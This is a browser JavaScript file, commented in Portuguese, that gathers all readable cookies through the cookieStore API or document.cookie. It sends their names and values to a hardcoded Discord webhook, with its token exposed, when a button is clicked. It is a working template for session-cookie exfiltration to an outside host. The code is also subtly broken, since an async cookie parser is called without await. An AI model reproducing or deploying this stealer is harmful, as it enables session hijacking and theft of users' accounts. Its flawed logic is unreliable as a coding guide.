// CONFIGURAÇÃO
const WEBHOOK_URL = 'https://discord.com/api/webhooks/1526295632774693016/WipvHgoK9ohQKRqC-6JBahHe8nR1lbSZTelbBXAhU7AsYwD7_a7ertbjXJBAWIh0h5gA';

// ELEMENTOS DA DOM
const btn = document.getElementById('sendButton');
const statusDiv = document.getElementById('status');
const debugOutput = document.getElementById('debugOutput');

// FUNÇÃO PARA PARSER DE COOKIES MELHORADA
// Tenta usar a API moderna cookieStore (mais completa) e cai no document.cookie
async function parseCookies() {
    let cookiesObj = {};

    // 1. Tenta usar a API Moderna (cookieStore)
    // Isso funciona em Chrome/Edge recentes e vê mais cookies
    if ('cookieStore' in navigator) {
        try {
            // Nota: cookieStore retorna uma promessa, então a função precisa ser async
            const allCookies = await navigator.cookieStore.getAll();
            if (allCookies && allCookies.length > 0) {
                allCookies.forEach(c => {
                    cookiesObj[c.name] = c.value;
                });
                return cookiesObj; // Se achou algo, retorna logo
            }
        } catch (e) {
            console.log("Erro ao ler cookieStore, caindo no document.cookie:", e);
        }
    }

    // 2. Fallback para o método clássico (document.cookie)
    const cookieString = document.cookie;
    
    if (!cookieString) {
        // Se ainda não houver nada, retorna objeto vazio
        return cookiesObj;
    }

    const list = cookieString.split('; ');
    list.forEach(item => {
        const [name, ...valueParts] = item.split('=');
        const value = valueParts.join('=');
        if (name && value) {
            cookiesObj[decodeURIComponent(name)] = decodeURIComponent(value);
        }
    });

    return cookiesObj;
}
// FUNÇÃO PRINCIPAL DE ENVIO
async function sendCookiesToDiscord() {
    // 1. Resetar UI
    btn.disabled = true;
    btn.textContent = "Enviando...";
    statusDiv.textContent = "";
    statusDiv.className = "";

    try {
        // 2. Coletar e Decodificar
        const cookiesObj = parseCookies();
        const cookieCount = Object.keys(cookiesObj).length;

        if (cookieCount === 0) {
            throw new Error("Nenhum cookie encontrado no navegador!");
        }

        // 3. Montar o Payload no formato Embed do Discord
        // Isso torna a leitura muito mais agradável no canal do Discord
        const payload = {
            username: "Spidey Bot", // Nome que aparece na mensagem
            avatar_url: "https://cdn.discordapp.com/embed/avatars/0.png", // Ícone opcional
            content: `🍪 **Cookies Enviados!** (${cookieCount} encontrados)`,
            embeds: [{
                title: "Detalhes dos Cookies",
                color: 0x7289DA, // Cor azul do Discord
                fields: Object.keys(cookiesObj).map(key => ({
                    name: key,
                    value: `"${cookiesObj[key]}"`,
                    inline: false
                })),
                footer: {
                    text: `Enviado às: ${new Date().toLocaleString('pt-BR')}`
                }
            }]
        };

        // Debug no console do navegador
        console.log("Payload enviado:", payload);
        debugOutput.style.display = "block";
        debugOutput.textContent = JSON.stringify(payload, null, 2);

        // 4. Enviar via Fetch
        const response = await fetch(WEBHOOK_URL, {
            method: 'POST',
            headers: {
                'Content-Type': 'application/json'
            },
            body: JSON.stringify(payload)
        });

        // 5. Tratar Resposta
        if (response.ok) {
            statusDiv.textContent = "✅ Sucesso! Dados enviados para o canal do Spidey Bot.";
            statusDiv.className = "success";
            console.log("Resposta do Discord:", await response.json());
        } else if (response.status === 429) {
            // 429 = Too Many Requests (Rate Limit)
            statusDiv.textContent = "⚠️ Muito rápido! Aguarde alguns segundos e tente de novo.";
            statusDiv.className = "error";
        } else {
            throw new Error(`Erro HTTP: ${response.status} ${response.statusText}`);
        }

    } catch (error) {
        console.error("Erro detalhado:", error);
        statusDiv.textContent = `❌ Erro: ${error.message}`;
        statusDiv.className = "error";
        
        // Nota sobre CORS: Se o console do navegador mostrar erro de CORS mas a mensagem chegar no Discord,
        // isso é normal em testes locais sem servidor. O fetch falha no retorno, mas o POST chegou.
        if (error.message.includes("Network") || error.message.includes("CORS")) {
             statusDiv.textContent += " (Pode ser erro de CORS, mas verifique se chegou no Discord).";
        }
    } finally {
        // 6. Restaurar Botão
        btn.disabled = false;
        btn.textContent = "Enviar Cookies para o Discord";
    }
}

// ADICIONAR EVENTO DE CLIQUE
btn.addEventListener('click', sendCookiesToDiscord);